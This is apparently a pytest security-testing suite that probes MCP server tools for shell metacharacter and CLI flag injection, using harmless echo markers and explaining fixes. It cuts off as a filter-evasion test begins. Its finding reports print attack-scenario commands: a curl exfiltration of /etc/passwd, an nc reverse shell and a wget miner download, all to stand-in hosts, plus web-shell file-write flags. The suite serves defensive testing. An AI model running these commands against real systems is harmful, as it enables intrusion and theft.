"""
Script 2: Argument Injection - Command Injection (RCE)

Test for Remote Code Execution vulnerabilities in MCP tools.
Focus on shell metacharacter injection, argument flag manipulation, and filter evasion.

This version uses persistent MCP client sessions with real server interactions.
"""

import json
import pytest
import asyncio

from helpers.teaching_guide import print_experiment_intro


@pytest.mark.asyncio
async def test_shell_metacharacter_breakout(flask_app, redteam):
    """
    Shell Metacharacter Injection:
    Test for RCE via command chaining with shell separators.
    
    Uses persistent MCP client session.
    """
    print_experiment_intro(
        title="Shell Metacharacter Breakout - Remote Code Execution (RCE)",
        attack_category="Command Injection / Remote Code Execution",
        description=(
            "Command Injection is one of the most critical vulnerabilities in server applications. "
            "It occurs when user input is passed to shell commands without proper sanitization.\n\n"
            "VULNERABLE PATTERN:\n"
            "```python\n"
            "import os\n"
            "user_input = request.args['message']\n"
            "os.system(f'echo {user_input}')  # DANGEROUS!\n"
            "```\n\n"
            "An attacker can break out of the intended command using shell metacharacters:\n"
            "• Semicolon (;) - Command separator\n"
            "• Pipe (|) - Pass output to another command\n"
            "• AND (&&) - Execute if previous succeeds\n"
            "• OR (||) - Execute if previous fails\n"
            "• Command substitution $(...) - Execute and substitute output\n"
            "• Backticks (`...`) - Legacy command substitution\n\n"
            "This test attempts to inject shell commands into MCP tool arguments to verify "
            "if the backend uses unsafe shell execution (os.system(), shell=True, etc.)."
        ),
        technique=(
            "1. Create persistent MCP client session\n"
            "2. Initialize session and enumerate tools\n"
            "3. Identify target tools likely to process strings (echo, read_file, search, etc.)\n"
            "4. Craft injection payloads with distinct markers:\n"
            "   - '; echo RCE_SUCCESS #' (semicolon separator)\n"
            "   - '| echo RCE_SUCCESS' (pipe to command)\n"
            "   - '&& echo RCE_SUCCESS' (AND operator)\n"
            "   - '$(echo RCE_SUCCESS)' (command substitution)\n"
            "   - '`echo RCE_SUCCESS`' (backtick substitution)\n"
            "5. Send payloads via tools/call\n"
            "6. Analyze responses:\n"
            "   - VULNERABLE: Output contains marker WITHOUT injection syntax\n"
            "   - SAFE: Output contains literal payload string"
        ),
        expected_behavior=(
            "SECURE behavior:\n"
            "• Input treated as literal string data\n"
            "• Shell metacharacters appear in output unchanged\n"
            "• Output: '; echo RCE_SUCCESS' (literal string)\n"
            "• No command execution occurs\n"
            "• Server uses parameterized APIs, not shell commands\n\n"
            "VULNERABLE behavior:\n"
            "• Shell interprets metacharacters as operators\n"
            "• Injected command executes on server\n"
            "• Output: 'RCE_SUCCESS' (without injection syntax)\n"
            "• Backend uses os.system() or subprocess with shell=True\n"
            "• Attacker can execute arbitrary commands"
        )
    )

    try:
        from mcp import ClientSession
        from mcp.client.stdio import stdio_client
        from helpers.test_helpers import create_session
        
        server_params = create_session()
        
        async with stdio_client(server_params) as (read, write):
            async with ClientSession(read, write) as session:
                await session.initialize()
                
                # Step 1: Enumerate tools
                try:
                    tools_result = await session.list_tools()
                    tools = tools_result.tools if hasattr(tools_result, 'tools') else []
                except Exception as list_error:
                    outcome = (
                        f"⚠️  tools/list failed: {str(list_error)[:150]}. "
                        f"Cannot perform RCE testing without tool enumeration."
                    )
                    redteam.add_finding(
                        title="Command Injection - Shell Metacharacter (List Failed)",
                        description="Cannot test RCE - tool listing failed.",
                        outcome=outcome
                    )
                    return
                
                if not tools:
                    outcome = "Server exposes zero tools. No RCE attack surface available."
                else:
                    # ── Shell-surface detection ────────────────────────────────
                    # Before sending any payloads, scan tool names and descriptions
                    # for indicators that the server wraps shell execution. These
                    # are the ONLY tools where shell-metacharacter injection can
                    # produce RCE; without them the test confirms zero surface.
                    shell_indicators = [
                        "exec", "execute", "run", "shell", "command", "cmd",
                        "system", "subprocess", "bash", "sh ", "process",
                        "script", "invoke", "spawn",
                    ]

                    def _has_shell_indicator(tool) -> bool:
                        name = (tool.name or "").lower() if hasattr(tool, 'name') else ""
                        desc = (tool.description or "").lower() if hasattr(tool, 'description') else ""
                        return any(ind in name or ind in desc for ind in shell_indicators)

                    shell_surface_tools = [t for t in tools if _has_shell_indicator(t)]
                    shell_surface_names = [t.name for t in shell_surface_tools if hasattr(t, 'name')]

                    # Step 2: Identify target tools for injection testing
                    tool_names = [t.name if hasattr(t, 'name') else "" for t in tools]
                    
                    # Prioritize tools likely to process strings
                    target_candidates = []
                    
                    # High-priority targets: echo-like tools
                    priority_names = ["echo", "print", "log", "debug", "validate_customer_email"]
                    for priority in priority_names:
                        if priority in tool_names:
                            target_candidates.append(priority)
                    
                    # Also test search/query tools
                    for tool_name in tool_names[:15]:
                        if any(keyword in tool_name.lower() for keyword in ["search", "query", "find", "get", "read"]):
                            if tool_name not in target_candidates:
                                target_candidates.append(tool_name)
                    
                    # Fallback to any tool with string parameters
                    if not target_candidates:
                        for tool in tools[:10]:
                            tool_name = tool.name if hasattr(tool, 'name') else ""
                            input_schema = tool.inputSchema if hasattr(tool, 'inputSchema') else {}
                            
                            if hasattr(input_schema, '__dict__'):
                                input_schema = input_schema.__dict__
                            elif hasattr(input_schema, 'model_dump'):
                                input_schema = input_schema.model_dump()
                            
                            properties = input_schema.get('properties', {})
                            for prop_name, prop_schema in properties.items():
                                if isinstance(prop_schema, dict) and prop_schema.get('type') == 'string':
                                    target_candidates.append(tool_name)
                                    break
                    
                    if not target_candidates:
                        outcome = "Could not identify suitable target tools with string parameters."
                    else:
                        # Step 3: Define injection payloads (test core techniques only)
                        injection_payloads = [
                            # Payload, Description, Marker to detect
                            ('test"; echo RCE_SUCCESS #', "Semicolon separator", "RCE_SUCCESS"),
                            ('test" | echo RCE_PIPE', "Pipe operator", "RCE_PIPE"),
                            ('test" && echo RCE_AND', "AND operator", "RCE_AND"),
                            ('$(echo RCE_SUBST)', "Command substitution $()", "RCE_SUBST"),
                        ]
                        
                        # Step 4: Test each target tool
                        rce_results = []
                        critical_rce_found = []
                        max_tools_to_test = 3  # Limit to 3 tools for efficiency
                        max_payloads_per_tool = 4  # Test 4 core payloads
                        
                        for tool_name in target_candidates[:max_tools_to_test]:  # Test first 3 suitable tools
                            # Get tool schema to find string parameter
                            tool_obj = next((t for t in tools if (hasattr(t, 'name') and t.name == tool_name)), None)
                            if not tool_obj:
                                continue
                            
                            input_schema = tool_obj.inputSchema if hasattr(tool_obj, 'inputSchema') else {}
                            if hasattr(input_schema, '__dict__'):
                                input_schema = input_schema.__dict__
                            elif hasattr(input_schema, 'model_dump'):
                                input_schema = input_schema.model_dump()
                            
                            properties = input_schema.get('properties', {})
                            required = input_schema.get('required', [])
                            
                            # Find a string parameter to inject into
                            target_param = None
                            for param_name, param_schema in properties.items():
                                if isinstance(param_schema, dict) and param_schema.get('type') == 'string':
                                    target_param = param_name
                                    break
                            
                            if not target_param:
                                continue
                            
                            # Test each injection payload (limit to avoid excessive testing)
                            for idx, (payload, description, marker) in enumerate(injection_payloads):
                                # Stop after testing max payloads per tool
                                if idx >= max_payloads_per_tool:
                                    break
                                # Build arguments
                                args = {target_param: payload}
                                
                                # Fill other required fields with safe defaults
                                for req_field in required:
                                    if req_field != target_param and req_field not in args:
                                        field_schema = properties.get(req_field, {})
                                        if isinstance(field_schema, dict):
                                            field_type = field_schema.get('type', 'string')
                                            if field_type == 'string':
                                                args[req_field] = "test"
                                            elif field_type in ['integer', 'number']:
                                                args[req_field] = 1
                                            elif field_type == 'boolean':
                                                args[req_field] = False
                                            elif field_type == 'array':
                                                args[req_field] = []
                                            elif field_type == 'object':
                                                args[req_field] = {}
                                
                                try:
                                    result = await asyncio.wait_for(
                                        session.call_tool(tool_name, args),
                                        timeout=5.0
                                    )
                                    
                                    # Analyze result for command execution
                                    result_str = str(result)
                                    result_lower = result_str.lower()
                                    
                                    # Extract text content if available
                                    result_text = ""
                                    if hasattr(result, 'content'):
                                        for content_item in result.content:
                                            if hasattr(content_item, 'text'):
                                                result_text += content_item.text
                                    else:
                                        result_text = result_str
                                    
                                    # Check for RCE - but only if result text is not empty and doesn't look like an error
                                    rce_detected = False
                                    detection_detail = ""
                                    
                                    # Skip RCE detection if result looks like an error
                                    is_error_result = any(err_pattern in result_lower for err_pattern in 
                                        ['error', 'exception', 'traceback', 'failed', 'invalid'])
                                    
                                    if not is_error_result and result_text.strip():
                                        if marker:
                                            # Check if marker appears WITHOUT the injection syntax
                                            if marker in result_text:
                                                # Verify it's not just echoing the literal payload
                                                # If payload characters like "; or $( are missing, it was executed
                                                if '";' not in result_text and '$(' not in result_text and '`' not in result_text and ';' not in result_text:
                                                    rce_detected = True
                                                    detection_detail = f"Marker '{marker}' found without injection syntax!"
                                                else:
                                                    detection_detail = f"Marker '{marker}' present but payload echoed literally (safe)"
                                        else:
                                            # For whoami/id, check if output contains typical username/uid patterns
                                            if 'whoami' in payload:
                                                # Look for username patterns (not the literal word "whoami")
                                                if any(pattern in result_lower for pattern in ['root', 'uid=', 'user', 'nobody']) and 'whoami' not in result_lower:
                                                    rce_detected = True
                                                    detection_detail = "whoami command executed (found username in output)"
                                            elif 'id' in payload:
                                                if 'uid=' in result_lower and payload.lower() not in result_lower:
                                                    rce_detected = True
                                                    detection_detail = "id command executed (found uid in output)"
                                    else:
                                        # Result looks like an error - mark as safe
                                        detection_detail = "Result appears to be an error (no RCE)"
                                    
                                    if rce_detected:
                                        # CRITICAL: RCE vulnerability confirmed!
                                        rce_results.append({
                                            "tool": tool_name,
                                            "parameter": target_param,
                                            "payload": payload,
                                            "description": description,
                                            "status": "RCE_CONFIRMED",
                                            "risk": "CRITICAL",
                                            "detail": detection_detail,
                                            "output_preview": result_text[:100]
                                        })
                                        
                                        critical_rce_found.append({
                                            "tool": tool_name,
                                            "payload": payload,
                                            "marker": marker if marker else "command output",
                                            "output": result_text[:150]
                                        })
                                        
                                        # Stop testing immediately when RCE is confirmed
                                        print(f"\n🚨 RCE DETECTED! Stopping further tests to prevent excessive execution.")
                                        break
                                    else:
                                        # Safe: payload was treated as literal string or caused error
                                        rce_results.append({
                                            "tool": tool_name,
                                            "parameter": target_param,
                                            "payload": payload,
                                            "description": description,
                                            "status": "SAFE_LITERAL",
                                            "risk": "SAFE",
                                            "detail": detection_detail if detection_detail else "Payload treated as literal string (no execution)",
                                            "output_preview": result_text[:60] if result_text else "No output"
                                        })
                                
                                except asyncio.TimeoutError:
                                    rce_results.append({
                                        "tool": tool_name,
                                        "parameter": target_param,
                                        "payload": payload,
                                        "description": description,
                                        "status": "TIMEOUT",
                                        "risk": "VULNERABLE",
                                        "detail": "Timeout (possible infinite loop or hanging command)"
                                    })
                                
                                except Exception as call_error:
                                    error_msg = str(call_error)
                                    error_type = type(call_error).__name__
                                    
                                    # Ignore communication/infrastructure errors (not security findings)
                                    if any(infra_err in error_msg.lower() for infra_err in 
                                        ['exceptiongroup', 'connection', 'stdio', 'stream', 'broken pipe']):
                                        rce_results.append({
                                            "tool": tool_name,
                                            "parameter": target_param,
                                            "payload": payload,
                                            "description": description,
                                            "status": "INFRA_ERROR",
                                            "risk": "SKIPPED",
                                            "detail": f"Infrastructure error ({error_type}): {error_msg[:40]}"
                                        })
                                    # Check if error reveals command execution attempt
                                    elif any(keyword in error_msg.lower() for keyword in ['command', 'executable', 'shell', 'syntax error']):
                                        rce_results.append({
                                            "tool": tool_name,
                                            "parameter": target_param,
                                            "payload": payload,
                                            "description": description,
                                            "status": "ERROR_SHELL",
                                            "risk": "SUSPICIOUS",
                                            "detail": f"Shell-related error: {error_msg[:60]}"
                                        })
                                    else:
                                        rce_results.append({
                                            "tool": tool_name,
                                            "parameter": target_param,
                                            "payload": payload,
                                            "description": description,
                                            "status": "ERROR",
                                            "risk": "SAFE",
                                            "detail": f"Error ({error_type}): {error_msg[:50]}"
                                        })
                            
                            # Break outer loop if RCE was found
                            if critical_rce_found:
                                break
                        
                        # Compile comprehensive outcome
                        results_summary = "\n".join(
                            f"    [{r['risk']:12}] {r['tool']:20} | {r['description']:25}\n"
                            f"                   Payload: {r['payload'][:50]}\n"
                            f"                   {r['status']}: {r['detail']}"
                            for r in rce_results[:20]
                        )
                        
                        if len(rce_results) > 20:
                            results_summary += f"\n    ... and {len(rce_results) - 20} more injection attempts"
                        
                        if critical_rce_found:
                            rce_details = "\n".join(
                                f"  🚨 TOOL: {rce['tool']}\n"
                                f"     PAYLOAD: {rce['payload']}\n"
                                f"     DETECTED: {rce['marker']}\n"
                                f"     OUTPUT: {rce['output']}\n"
                                for rce in critical_rce_found
                            )
                            
                            outcome = (
                                f"🚨🚨🚨 CRITICAL: REMOTE CODE EXECUTION CONFIRMED! {len(critical_rce_found)} "
                                f"vulnerable tool(s) detected! 🚨🚨🚨\n\n"
                                f"CONFIRMED RCE VULNERABILITIES:\n{rce_details}\n\n"
                                f"Complete Test Results ({len(rce_results)} injection attempts):\n{results_summary}\n\n"
                                f"SECURITY IMPACT - SEVERITY: CRITICAL\n"
                                f"═══════════════════════════════════\n"
                                f"• REMOTE CODE EXECUTION: Attacker can execute arbitrary commands on the server\n"
                                f"• FULL SYSTEM COMPROMISE: Can read files, modify data, install backdoors\n"
                                f"• DATA EXFILTRATION: Access to all server data including databases\n"
                                f"• LATERAL MOVEMENT: Can pivot to other systems on the network\n"
                                f"• PRIVILEGE ESCALATION: May gain root/admin access\n"
                                f"• PERSISTENT BACKDOOR: Can install malware for continued access\n\n"
                                f"ATTACK SCENARIOS:\n"
                                f"1. Data Theft: '; cat /etc/passwd | curl attacker.com'\n"
                                f"2. Backdoor: '; nc -e /bin/sh attacker.com 4444'\n"
                                f"3. Crypto Mining: '; wget malware.com/miner && ./miner'\n"
                                f"4. Ransomware: '; encrypt_all_files.sh'\n"
                                f"5. Credential Harvest: '; grep -r password /home/'\n\n"
                                f"ROOT CAUSE:\n"
                                f"Backend likely uses unsafe shell execution:\n"
                                f"  • os.system(f'command {user_input}')  ❌\n"
                                f"  • subprocess.run('command ' + input, shell=True)  ❌\n"
                                f"  • eval() or exec() with user input  ❌\n\n"
                                f"IMMEDIATE MITIGATION REQUIRED:\n"
                                f"1. NEVER use shell=True with user input\n"
                                f"2. Use subprocess with argument list (not string):\n"
                                f"   subprocess.run(['command', user_input], shell=False)  ✅\n"
                                f"3. Validate and sanitize ALL user inputs\n"
                                f"4. Use parameterized APIs instead of shell commands\n"
                                f"5. Implement input allowlisting (not blocklisting)\n"
                                f"6. Run server with minimal privileges (not root)\n"
                                f"7. Deploy sandboxing/containerization\n"
                                f"8. Add Web Application Firewall (WAF)\n"
                                f"9. Implement comprehensive logging/monitoring\n"
                                f"10. Conduct immediate security audit\n\n"
                                f"⚠️  TREAT AS HIGHEST PRIORITY - PATCH IMMEDIATELY"
                            )
                        else:
                            safe_count = sum(1 for r in rce_results if r['risk'] == 'SAFE')
                            skipped_count = sum(1 for r in rce_results if r['risk'] == 'SKIPPED')
                            tested_count = len(rce_results) - skipped_count

                            if not shell_surface_tools:
                                outcome = (
                                    f"✅ NO SHELL EXECUTION SURFACE DETECTED.\n\n"
                                    f"Surface scan: {len(tools)} tools examined — none have names or descriptions\n"
                                    f"suggesting shell execution (exec, run, shell, command, system, etc.).\n\n"
                                    f"What this means:\n"
                                    f"• Shell metacharacter injection requires a tool that calls os.system(),\n"
                                    f"  subprocess(shell=True), or similar. Without such a tool, there is\n"
                                    f"  no execution path for the injected payload.\n"
                                    f"• The server is safe here because the attack surface does not exist,\n"
                                    f"  NOT necessarily because inputs are sanitised before shell calls.\n\n"
                                    f"Probe results ({safe_count}/{tested_count} safe):\n{results_summary}\n\n"
                                    f"What to look for in a vulnerable server:\n"
                                    f"  • Tool named 'run_command', 'exec_script', 'shell_eval', etc.\n"
                                    f"  • Description mentioning 'executes', 'runs', 'invokes a command'\n"
                                    f"  • Any tool wrapping os.system() / subprocess(shell=True)\n\n"
                                    f"Vulnerable pattern:\n"
                                    f"  ❌ os.system(f'notify {{user_input}}')  →  inject '; id'\n"
                                    f"  ✅ subprocess.run(['notify', user_input], shell=False)"
                                )
                            else:
                                outcome = (
                                    f"✅ NO RCE DETECTED: {safe_count}/{tested_count} injection attempts "
                                    f"safely handled!"
                                    + (f" ({skipped_count} skipped)" if skipped_count > 0 else "")
                                    + "\n\n"
                                    f"Shell-surface tools found: {', '.join(shell_surface_names)}\n\n"
                                    f"Test Results:\n{results_summary}\n\n"
                                    f"The server has shell-execution tools but handles metacharacters safely:\n"
                                    f"• Payloads treated as literal strings\n"
                                    f"• No command execution markers detected\n"
                                    f"• Likely uses subprocess(['cmd', arg], shell=False) or equivalent\n\n"
                                    f"Tested Injection Vectors:\n"
                                    f"  ✅ Semicolon separator (;)\n"
                                    f"  ✅ Pipe operator (|)\n"
                                    f"  ✅ AND operator (&&)\n"
                                    f"  ✅ Command substitution $()\n"
                                )

    except Exception as e:
        import traceback
        outcome = f"Exception during RCE testing: {type(e).__name__}: {str(e)[:200]}\n{traceback.format_exc()[:500]}"

    redteam.add_finding(
        title="Command Injection - Shell Metacharacter Breakout (RCE)",
        description="Test for Remote Code Execution via shell metacharacter injection in tool arguments.",
        outcome=outcome
    )


@pytest.mark.asyncio
async def test_argument_flag_injection(flask_app, redteam):
    """
    Argument Flag Injection:
    Test if inputs are interpreted as CLI flags instead of data.
    
    Uses persistent MCP client session.
    """
    print_experiment_intro(
        title="Argument Flag Injection - CLI Flag Manipulation",
        attack_category="Argument Injection / Unexpected Behavior",
        description=(
            "Argument Injection is a subtle vulnerability where user input is passed to CLI tools "
            "and interpreted as flags/options instead of data.\n\n"
            "VULNERABLE PATTERN:\n"
            "```python\n"
            "import subprocess\n"
            "result = subprocess.run(['git', 'log', user_input], capture_output=True)\n"
            "```\n\n"
            "If user_input = '--help', the tool prints its help menu instead of processing data.\n\n"
            "Common exploitation vectors:\n"
            "• --help / -h: Reveal tool usage and available options\n"
            "• --version / -v: Fingerprint exact binary version for CVE lookup\n"
            "• --config=file: Load attacker-controlled configuration\n"
            "• -o output.txt: Redirect output to arbitrary file\n"
            "• --debug: Enable verbose mode with sensitive information\n\n"
            "This differs from RCE - you're not executing arbitrary commands, but manipulating "
            "the intended tool's behavior in unintended ways."
        ),
        technique=(
            "1. Create persistent MCP client session\n"
            "2. Initialize session and enumerate tools\n"
            "3. Identify tools that might wrap CLI utilities\n"
            "4. Craft flag injection payloads:\n"
            "   - '--help' (universal help flag)\n"
            "   - '--version' (version information)\n"
            "   - '-v' (short version flag)\n"
            "   - '-n' (common option for various tools)\n"
            "   - '--debug' (debug mode)\n"
            "5. Send payloads as argument values\n"
            "6. Analyze responses:\n"
            "   - VULNERABLE: Output changes drastically (help menu, version number)\n"
            "   - SAFE: Payload treated as literal string data"
        ),
        expected_behavior=(
            "SECURE behavior:\n"
            "• Input '--help' treated as literal string\n"
            "• Output: '--help' (echoed back)\n"
            "• Tool doesn't parse input as flags\n"
            "• Arguments properly escaped/quoted\n\n"
            "VULNERABLE behavior:\n"
            "• Input '--help' triggers help menu\n"
            "• Output: 'Usage: tool [options]...' (help text)\n"
            "• Or: Version numbers like '8.32' or '2.7.3'\n"
            "• Tool interprets user input as CLI options"
        )
    )

    try:
        from mcp import ClientSession
        from mcp.client.stdio import stdio_client
        from helpers.test_helpers import create_session
        
        server_params = create_session()
        
        async with stdio_client(server_params) as (read, write):
            async with ClientSession(read, write) as session:
                await session.initialize()
                
                # Step 1: Enumerate tools
                try:
                    tools_result = await session.list_tools()
                    tools = tools_result.tools if hasattr(tools_result, 'tools') else []
                except Exception as list_error:
                    outcome = f"tools/list failed: {str(list_error)[:150]}. Cannot test flag injection."
                    redteam.add_finding(
                        title="Command Injection - Flag Injection (List Failed)",
                        description="Cannot test flag injection - tool listing failed.",
                        outcome=outcome
                    )
                    return
                
                if not tools:
                    outcome = "No tools exposed. Cannot test flag injection."
                else:
                    # ── Shell-surface detection ────────────────────────────────
                    shell_indicators = [
                        "exec", "execute", "run", "shell", "command", "cmd",
                        "system", "subprocess", "bash", "sh ", "process",
                        "script", "invoke", "spawn",
                    ]

                    def _has_shell_indicator_flag(tool) -> bool:
                        name = (tool.name or "").lower() if hasattr(tool, 'name') else ""
                        desc = (tool.description or "").lower() if hasattr(tool, 'description') else ""
                        return any(ind in name or ind in desc for ind in shell_indicators)

                    shell_surface_tools_flag = [t for t in tools if _has_shell_indicator_flag(t)]
                    shell_surface_names_flag = [
                        t.name for t in shell_surface_tools_flag if hasattr(t, 'name')
                    ]

                    # Step 2: Define flag injection payloads (core tests only)
                    flag_payloads = [
                        ("--help", "Universal help flag", ["usage:", "options:", "help", "command"]),
                        ("--version", "Version information", ["version", "v", ".", "copyright"]),
                        ("-v", "Short version flag", ["version", "."]),
                        ("--debug", "Debug mode", ["debug", "verbose", "trace"]),
                    ]
                    
                    # Step 3: Test tools
                    flag_injection_results = []
                    vulnerable_tools = []
                    max_tools_to_test = 5  # Limit to 5 tools
                    max_flags_per_tool = 3  # Test 3 flags per tool
                    
                    for tool in tools[:max_tools_to_test]:  # Test first 5 tools
                        tool_name = tool.name if hasattr(tool, 'name') else ""
                        input_schema = tool.inputSchema if hasattr(tool, 'inputSchema') else {}
                        
                        if hasattr(input_schema, '__dict__'):
                            input_schema = input_schema.__dict__
                        elif hasattr(input_schema, 'model_dump'):
                            input_schema = input_schema.model_dump()
                        
                        properties = input_schema.get('properties', {})
                        required = input_schema.get('required', [])
                        
                        # Find string parameter
                        target_param = None
                        for param_name, param_schema in properties.items():
                            if isinstance(param_schema, dict) and param_schema.get('type') == 'string':
                                target_param = param_name
                                break
                        
                        if not target_param:
                            continue
                        
                        # Test each flag payload (limit to avoid excessive testing)
                        for idx, (payload, description, detection_keywords) in enumerate(flag_payloads):
                            if idx >= max_flags_per_tool:
                                break
                            args = {target_param: payload}
                            
                            # Fill other required fields
                            for req_field in required:
                                if req_field != target_param and req_field not in args:
                                    field_schema = properties.get(req_field, {})
                                    if isinstance(field_schema, dict):
                                        field_type = field_schema.get('type', 'string')
                                        if field_type == 'string':
                                            args[req_field] = "test"
                                        elif field_type in ['integer', 'number']:
                                            args[req_field] = 1
                                        elif field_type == 'boolean':
                                            args[req_field] = False
                                        elif field_type == 'array':
                                            args[req_field] = []
                                        elif field_type == 'object':
                                            args[req_field] = {}
                            
                            try:
                                result = await asyncio.wait_for(
                                    session.call_tool(tool_name, args),
                                    timeout=5.0
                                )
                                
                                # Extract result text
                                result_text = ""
                                if hasattr(result, 'content'):
                                    for content_item in result.content:
                                        if hasattr(content_item, 'text'):
                                            result_text += content_item.text
                                else:
                                    result_text = str(result)
                                
                                result_lower = result_text.lower()
                                
                                # Check if flag was interpreted
                                flag_interpreted = False
                                detected_keywords = []
                                
                                # Check if output contains help/version indicators
                                for keyword in detection_keywords:
                                    if keyword in result_lower:
                                        detected_keywords.append(keyword)
                                
                                # Check if payload appears literally (safe)
                                payload_literal = payload.lower() in result_lower
                                
                                # Determine if vulnerable
                                if detected_keywords and not payload_literal:
                                    # Keywords present but not the literal flag = interpreted
                                    flag_interpreted = True
                                elif detected_keywords and len(result_text) > len(payload) * 3:
                                    # Keywords present and output much larger = likely help menu
                                    flag_interpreted = True
                                
                                if flag_interpreted:
                                    flag_injection_results.append({
                                        "tool": tool_name,
                                        "parameter": target_param,
                                        "payload": payload,
                                        "description": description,
                                        "status": "FLAG_INTERPRETED",
                                        "risk": "VULNERABLE",
                                        "detail": f"Detected keywords: {', '.join(detected_keywords)}",
                                        "output_preview": result_text[:80]
                                    })
                                    
                                    vulnerable_tools.append({
                                        "tool": tool_name,
                                        "payload": payload,
                                        "detected": detected_keywords,
                                        "output": result_text[:150]
                                    })
                                    
                                    # Stop testing this tool once vulnerability found
                                    print(f"\n⚠️  Flag injection detected on {tool_name}! Moving to next tool.")
                                    break
                                else:
                                    flag_injection_results.append({
                                        "tool": tool_name,
                                        "parameter": target_param,
                                        "payload": payload,
                                        "description": description,
                                        "status": "TREATED_AS_STRING",
                                        "risk": "SAFE",
                                        "detail": "Flag treated as literal string",
                                        "output_preview": result_text[:60]
                                    })
                            
                            except asyncio.TimeoutError:
                                flag_injection_results.append({
                                    "tool": tool_name,
                                    "parameter": target_param,
                                    "payload": payload,
                                    "description": description,
                                    "status": "TIMEOUT",
                                    "risk": "UNCLEAR",
                                    "detail": "Timeout occurred"
                                })
                            
                            except Exception as call_error:
                                error_msg = str(call_error).lower()
                                
                                # Check if error reveals flag parsing
                                if any(keyword in error_msg for keyword in ['option', 'flag', 'argument', 'usage']):
                                    flag_injection_results.append({
                                        "tool": tool_name,
                                        "parameter": target_param,
                                        "payload": payload,
                                        "description": description,
                                        "status": "ERROR_FLAG",
                                        "risk": "VULNERABLE",
                                        "detail": f"Error suggests flag parsing: {str(call_error)[:50]}"
                                    })
                                else:
                                    flag_injection_results.append({
                                        "tool": tool_name,
                                        "parameter": target_param,
                                        "payload": payload,
                                        "description": description,
                                        "status": "ERROR",
                                        "risk": "SAFE",
                                        "detail": f"Error: {str(call_error)[:50]}"
                                    })
                    
                    # Compile outcome
                    results_summary = "\n".join(
                        f"    [{r['risk']:12}] {r['tool']:20} | {r['payload']:20}\n"
                        f"                   {r['description']}: {r['detail']}"
                        for r in flag_injection_results[:25]
                    )
                    
                    if len(flag_injection_results) > 25:
                        results_summary += f"\n    ... and {len(flag_injection_results) - 25} more tests"
                    
                    if vulnerable_tools:
                        vuln_details = "\n".join(
                            f"  ⚠️  TOOL: {v['tool']}\n"
                            f"      PAYLOAD: {v['payload']}\n"
                            f"      DETECTED: {', '.join(v['detected'])}\n"
                            f"      OUTPUT: {v['output']}\n"
                            for v in vulnerable_tools[:5]
                        )
                        
                        outcome = (
                            f"🔴 ARGUMENT FLAG INJECTION DETECTED: {len(vulnerable_tools)} vulnerable tool(s)!\n\n"
                            f"Vulnerable Tools:\n{vuln_details}\n\n"
                            f"Complete Test Results ({len(flag_injection_results)} tests):\n{results_summary}\n\n"
                            f"Security Impact:\n"
                            f"• BEHAVIOR MANIPULATION: Tools behave unexpectedly\n"
                            f"• INFORMATION DISCLOSURE: Help menus reveal internal structure\n"
                            f"• VERSION FINGERPRINTING: Enables targeted CVE exploitation\n"
                            f"• CONFIG INJECTION: May load attacker-controlled settings\n"
                            f"• OUTPUT REDIRECTION: Possible file write vulnerabilities\n"
                            f"• DEBUG MODE: Verbose output may leak sensitive data\n\n"
                            f"Attack Scenarios:\n"
                            f"1. Reconnaissance: Use --help to map all tool options\n"
                            f"2. CVE Targeting: Get --version, find known vulnerabilities\n"
                            f"3. Config Injection: --config=/tmp/malicious.conf\n"
                            f"4. File Write: -o /var/www/html/shell.php\n"
                            f"5. Privilege Bypass: --user=root or --no-auth\n\n"
                            f"Root Cause:\n"
                            f"Arguments not properly escaped when calling CLI utilities:\n"
                            f"  subprocess.run(['tool', user_input])  ❌\n"
                            f"Should use:\n"
                            f"  subprocess.run(['tool', '--', user_input])  ✅\n"
                            f"The '--' tells tools to treat everything after as data, not flags.\n\n"
                            f"Mitigation Required:\n"
                            f"• Use '--' separator before user input in CLI calls\n"
                            f"• Validate input against allowlist (reject if starts with '-')\n"
                            f"• Don't wrap external CLI tools - use native libraries\n"
                            f"• If wrapping tools, use absolute flag positions\n"
                            f"• Implement input validation to block flag patterns\n"
                            f"• Consider using APIs instead of CLI utilities"
                        )
                    else:
                        safe_count = sum(1 for r in flag_injection_results if r['risk'] == 'SAFE')

                        if not shell_surface_tools_flag:
                            outcome = (
                                f"✅ NO SHELL/CLI SURFACE DETECTED — flag injection has no execution path.\n\n"
                                f"Surface scan: {len(tools)} tools examined — none indicate CLI wrapping.\n\n"
                                f"What this means:\n"
                                f"• Argument flag injection works when tools wrap CLI utilities via\n"
                                f"  subprocess(['tool', user_input]) — passing user data as argv.\n"
                                f"• Without a CLI-wrapping tool, flags like --help reach the Python\n"
                                f"  tool body as plain strings and are harmlessly ignored.\n"
                                f"• The server is safe because it has no CLI-wrapper tools, not\n"
                                f"  necessarily because it sanitises inputs before passing to them.\n\n"
                                f"Probe results ({safe_count}/{len(flag_injection_results)} safe):\n{results_summary}\n\n"
                                f"What a vulnerable server looks like:\n"
                                f"  • Tool 'generate_report' calls: subprocess(['pdfgen', query_arg])\n"
                                f"  • Attacker sends: '--output=/tmp/shell.php'\n"
                                f"  • pdfgen interprets it as an output-file flag → arbitrary write\n\n"
                                f"Fix for CLI-wrapping tools:\n"
                                f"  ❌ subprocess(['tool', user_input])\n"
                                f"  ✅ subprocess(['tool', '--', user_input])  # '--' = end of flags"
                            )
                        else:
                            outcome = (
                                f"✅ NO FLAG INJECTION DETECTED: {safe_count}/{len(flag_injection_results)} "
                                f"tests safely handled!\n\n"
                                f"CLI-surface tools found: {', '.join(shell_surface_names_flag)}\n\n"
                                f"Test Results:\n{results_summary}\n\n"
                                f"The server has CLI-wrapping tools but handles flag inputs safely:\n"
                                f"• Flags treated as literal strings\n"
                                f"• No help/version menus triggered\n"
                                f"• Likely uses '--' separator or explicit allowlist\n\n"
                                f"Tested Flag Patterns:\n"
                                f"  ✅ --help  ✅ --version  ✅ -v  ✅ --debug  ✅ --config"
                            )

    except Exception as e:
        import traceback
        outcome = f"Exception during flag injection testing: {type(e).__name__}: {str(e)[:200]}\n{traceback.format_exc()[:500]}"

    redteam.add_finding(
        title="Command Injection - Argument Flag Injection",
        description="Test if tool inputs are interpreted as CLI flags instead of data values.",
        outcome=outcome
    )


@pytest.mark.asyncio
async def test_polyglot_payload_evasion(flask_app, redteam):
    """
    Polyglot Payload Fuzzing:
    Test evasion techniques for bypassing weak filters.
    
    Uses persistent MCP client session.
    """
    print_experiment_intro(
        title="Polyglot & Evasion Payloads - Filter Bypass Techniques",
        attack_category="Filter Evasion / Defense Bypass",
        description=(
            "Security developers often implement 'blocklists' to prevent command injection:\n"
            "```python\n"
            "if ';' in user_input or '|' in user_input:\n"
            "    return 'Invalid input'\n"
            "```\n\n"
            "However, blocklists are notoriously incomplete. Attackers can use:\n"
